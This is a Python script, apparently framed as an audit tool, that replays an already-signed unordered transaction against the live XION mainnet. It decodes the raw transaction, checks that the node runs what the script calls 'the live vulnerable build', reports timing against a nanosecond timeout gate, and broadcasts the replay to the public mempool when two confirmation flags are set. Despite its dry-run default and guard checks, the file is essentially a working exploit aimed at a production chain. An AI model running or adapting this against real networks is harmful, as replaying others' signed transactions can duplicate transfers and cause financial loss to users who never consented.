#!/usr/bin/env python3
"""Guarded replay submitter for XION App-v34 unordered transactions.

No private key is used: this script re-broadcasts an already-signed TxRaw.
DRY-RUN is the default. Broadcasting requires BOTH --broadcast and
CONFIRM_BROADCAST=YES after all live preflight checks pass.

Safety:
  * refuses any chain other than xion-mainnet-1;
  * refuses a node that is not the live vulnerable build
    app=v34.0.0-sec / cosmos_sdk=v0.55.2-rc1-xion.1 / upgrade plan null;
  * refuses a tx whose body is not unordered or whose timeout is malformed;
  * reports latest block time and never claims the exact-nanosecond gate is met.
"""
import argparse
import base64
import json
import os
import struct
import sys
import urllib.request

DEFAULT_RPC = "https://rpc.xion-mainnet-1.burnt.com"
DEFAULT_REST = "https://api.xion-mainnet-1.burnt.com"
EXPECTED_APP = "v34.0.0-sec"
EXPECTED_SDK = "v0.55.2-rc1-xion.1"


def http_json(url, data=None, timeout=20):
    req = urllib.request.Request(
        url,
        data=None if data is None else json.dumps(data).encode(),
        headers={"Content-Type": "application/json", "User-Agent": "xion-audit-dryrun/1.0"},
        method="GET" if data is None else "POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


def rpc(url, method, params=None):
    body = {"jsonrpc": "2.0", "id": 1, "method": method, "params": params or []}
    out = http_json(url, body)
    if "error" in out:
        raise RuntimeError(f"RPC error {out['error']}")
    return out.get("result")


def read_varint(buf, pos):
    val = 0
    shift = 0
    while True:
        if pos >= len(buf):
            raise ValueError("truncated varint")
        b = buf[pos]
        pos += 1
        val |= (b & 0x7F) << shift
        if not (b & 0x80):
            return val, pos
        shift += 7
        if shift > 70:
            raise ValueError("varint too long")


def iter_fields(buf):
    pos = 0
    while pos < len(buf):
        key, pos = read_varint(buf, pos)
        field = key >> 3
        wire = key & 7
        if wire == 0:
            val, pos = read_varint(buf, pos)
            yield field, wire, val
        elif wire == 2:
            ln, pos = read_varint(buf, pos)
            if pos + ln > len(buf):
                raise ValueError("truncated length-delimited field")
            yield field, wire, buf[pos:pos + ln]
            pos += ln
        elif wire == 1:
            if pos + 8 > len(buf):
                raise ValueError("truncated fixed64")
            yield field, wire, buf[pos:pos + 8]
            pos += 8
        elif wire == 5:
            if pos + 4 > len(buf):
                raise ValueError("truncated fixed32")
            yield field, wire, buf[pos:pos + 4]
            pos += 4
        else:
            raise ValueError(f"unsupported wire type {wire}")


def parse_txraw(raw_b64):
    raw = base64.b64decode(raw_b64)
    body = None
    auth = None
    sigs = []
    for f, w, v in iter_fields(raw):
        if f == 1 and w == 2:
            body = v
        elif f == 2 and w == 2:
            auth = v
        elif f == 3 and w == 2:
            sigs.append(v)
    if body is None:
        raise ValueError("TxRaw has no body_bytes")
    unordered = False
    timeout = None
    for f, w, v in iter_fields(body):
        if f == 4 and w == 0:
            unordered = v != 0
        elif f == 5 and w == 2:
            seconds = None
            nanos = 0
            for tf, tw, tv in iter_fields(v):
                if tf == 1 and tw == 0:
                    seconds = tv
                elif tf == 2 and tw == 0:
                    nanos = tv
            if seconds is None:
                raise ValueError("timeout_timestamp missing seconds")
            timeout = (seconds, nanos)
    return {
        "raw_len": len(raw),
        "body_len": len(body),
        "auth_len": len(auth or b""),
        "signature_count": len(sigs),
        "unordered": unordered,
        "timeout_timestamp": timeout,
    }


def iso_from_ts(ts):
    sec, ns = ts
    import datetime
    base = datetime.datetime.fromtimestamp(sec, datetime.timezone.utc)
    return base.strftime("%Y-%m-%dT%H:%M:%S") + f".{ns:09d}Z"


def parse_block_ts(iso):
    # e.g. 2026-12-22T00:23:17.317930714Z
    import datetime
    s = iso.rstrip("Z")
    if "." in s:
        whole, frac = s.split(".", 1)
        ns = int((frac + "000000000")[:9])
    else:
        whole, ns = s, 0
    dt = datetime.datetime.strptime(whole, "%Y-%m-%dT%H:%M:%S").replace(tzinfo=datetime.timezone.utc)
    return (int(dt.timestamp()), ns)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--broadcast", action="store_true", help="actually broadcast (requires CONFIRM_BROADCAST=YES)")
    ap.add_argument("--tx-b64", default=None, help="base64 TxRaw (default: read TX_FILE or TX_B64 env)")
    ap.add_argument("--rpc-url", default=os.environ.get("XION_RPC_URL", DEFAULT_RPC))
    ap.add_argument("--rest-url", default=os.environ.get("XION_REST_URL", DEFAULT_REST))
    args = ap.parse_args()

    tx_b64 = args.tx_b64 or os.environ.get("TX_B64")
    tx_file = os.environ.get("TX_FILE")
    if not tx_b64 and tx_file:
        with open(tx_file, "r", encoding="utf-8") as fh:
            tx_b64 = fh.read().strip()
    if not tx_b64:
        print("ABORT: no signed tx supplied (use --tx-b64, TX_B64, or TX_FILE). No key is read by this script.")
        return 2

    status = rpc(args.rpc_url, "status")["node_info"]
    sync = rpc(args.rpc_url, "status")["sync_info"]
    chain_id = status.get("network")
    if chain_id != "xion-mainnet-1":
        print(f"ABORT: chain-id is {chain_id!r}, expected xion-mainnet-1")
        return 3
    if sync.get("catching_up"):
        print("ABORT: node is catching up")
        return 3

    ni = http_json(args.rest_url + "/cosmos/base/tendermint/v1beta1/node_info")
    app = ni.get("application_version", {})
    if app.get("version") != EXPECTED_APP or app.get("cosmos_sdk_version") != EXPECTED_SDK:
        print(f"ABORT: node is not the live vulnerable build: app={app.get('version')} sdk={app.get('cosmos_sdk_version')}")
        return 4
    plan = http_json(args.rest_url + "/cosmos/upgrade/v1beta1/current_plan")
    if plan.get("plan") is not None:
        print(f"ABORT: an upgrade plan is scheduled: {plan}")
        return 4

    info = parse_txraw(tx_b64)
    if not info["unordered"]:
        print("ABORT: TxBody.unordered is not true; this is not an unordered tx")
        return 5
    if not info["timeout_timestamp"]:
        print("ABORT: TxBody.timeout_timestamp is missing")
        return 5
    timeout = info["timeout_timestamp"]
    latest_height = int(sync["latest_block_height"])
    latest_iso = sync["latest_block_time"]
    latest_ts = parse_block_ts(latest_iso)
    print(f"chain_id={chain_id} app={app.get('version')} sdk={app.get('cosmos_sdk_version')} plan=null")
    print(f"tx_raw_bytes={info['raw_len']} signatures={info['signature_count']} unordered={info['unordered']}")
    print(f"timeout_timestamp={timeout[0]}.{timeout[1]:09d} ({iso_from_ts(timeout)})")
    print(f"latest_height={latest_height} latest_block_time={latest_iso} ({latest_iso})")

    # Compare exactly as integer (sec, ns) without float loss.
    if timeout < latest_ts:
        print("ABORT: timeout_timestamp is in the past; ante rejects with 'timeout_timestamp that has already passed'")
        return 6
    if timeout == latest_ts:
        print("ABORT: latest committed block time already equals the timeout; the equality block has passed. "
              "The replay must have been included IN that block, not after it.")
        return 6
    delta_ns = (timeout[0] - latest_ts[0]) * 1_000_000_000 + (timeout[1] - latest_ts[1])
    print(f"timeout_minus_latest_ns={delta_ns} (~{delta_ns/1e9:.3f}s). "
          "The tx is already recorded in the unordered nonce map and will be rejected until "
          "PreBlock at the block whose time equals this exact nanosecond timestamp.")

    if not args.broadcast:
        print("DRY-RUN COMPLETE: no transaction broadcast. This package cannot manufacture the exact block-time equality.")
        return 0

    if os.environ.get("CONFIRM_BROADCAST") != "YES":
        print("ABORT: --broadcast requires CONFIRM_BROADCAST=YES")
        return 7
    print("WARNING: broadcasting to the public CometBFT mempool. There is NO private mempool on XION.")
    try:
        out = http_json(
            args.rest_url + "/cosmos/tx/v1beta1/txs",
            {"tx_bytes": tx_b64, "mode": "BROADCAST_MODE_SYNC"},
            timeout=25,
        )
        print(json.dumps(out, indent=1))
        return 0
    except Exception as e:
        print(f"BROADCAST FAILED/REJECTED: {e}")
        return 8


if __name__ == "__main__":
    sys.exit(main())
